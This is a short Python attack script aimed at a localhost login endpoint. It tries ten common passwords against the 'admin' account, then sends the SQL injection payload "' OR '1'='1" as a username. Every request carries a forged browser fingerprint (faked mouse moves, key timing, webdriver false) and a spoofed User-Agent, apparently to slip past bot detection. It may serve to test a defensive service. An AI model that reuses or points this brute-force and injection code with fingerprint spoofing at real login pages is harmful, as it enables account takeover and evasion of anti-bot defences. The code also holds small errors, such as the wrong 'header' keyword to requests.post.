# bruteforce + sql injection with singular sessions


import time
import uuid
import requests

TARGET = "http://localhost:8000/ingest/login"

COMMON_PASSWORDS = [
    "123456", "password", "admin", "letmein", "qwerty",
    "111111", "welcome", "abc123", "iloveyou", "monkey",
]


def fake_client() -> dict:
    return {
        "screen_w": 1920,
        "screen_h": 1080,
        "viewport_w": 1280,
        "viewport_h": 720,
        "timezone": "Europe/Berlin",
        "language": "en-US",
        "touch": False,
        "ms_on_page": 4200,
        "webdriver": False,
        "hardware_concurrency": 8,
        "device_memory": 8,
        "color_depth": 24,
        "pixel_ratio": 1,
        "platform": "Win32",
        "languages": "en-US,en",
        "referrer": "",
        "key_count": 12,
        "paste_count": 0,
        "mouse_moves": 40,
        "tab_hidden_count": 0,
        "avg_key_interval_ms": 180,
        "ms_to_first_input": 900,
    }


def send_attempt(username: str, password: str) -> requests.Response:
    payload = {
        "username": username,
        "password": password,
        "session_id": str(uuid.uuid4()),
        "client": fake_client(),
    }
    return requests.post(TARGET, header={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Wind64; x64) AppleWebKit/537.36"}, json=payload, timeout=5)


def brute_force(username: str, passwords: list[str]) -> None:
    print(f"\n--- Brute force against {username} ---")
    for i, password in enumerate(passwords, start=1):
        response = send_attempt(username, password)
        print(f"[{i:02}/{len(passwords)}] password={password!r:<15} -> {response.status_code}")
        #time.sleep(0.2)


def sql_injection(username_field: str) -> None:
    print("\n--- SQL injection attempt ---")
    response = send_attempt(username_field, "irrelevant")
    print(f"payload={username_field!r} -> {response.status_code}")
    print(f"response body: {response.text[:200]}")


if __name__ == "__main__":
    brute_force("admin", COMMON_PASSWORDS)
    sql_injection("' OR '1'='1")